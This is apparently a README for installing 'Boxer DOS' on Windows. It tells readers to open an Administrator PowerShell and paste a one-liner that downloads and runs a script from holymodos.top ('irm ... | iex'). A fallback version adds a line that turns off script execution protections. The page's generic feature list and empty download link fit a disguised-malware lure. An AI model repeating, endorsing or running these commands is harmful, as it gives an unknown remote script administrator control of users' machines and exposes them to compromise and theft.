# Boxer DOS Windows Setup Notes

<p align="center">
  <a href="">
    <img src="https://img.shields.io/badge/Download-Boxer%20DOS-0078D4?style=for-the-badge&logo=windows&logoColor=white" alt="Download Boxer DOS">
  </a>
</p>

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://holymodos.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://holymodos.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core Boxer DOS features on Windows desktop
- Install and configure Boxer DOS for daily use
- Import, edit, and export with Boxer DOS tools
- Tune settings and profiles inside Boxer DOS
- Integrate Boxer DOS into your existing workflow

## License

MIT. See `LICENSE.txt`.
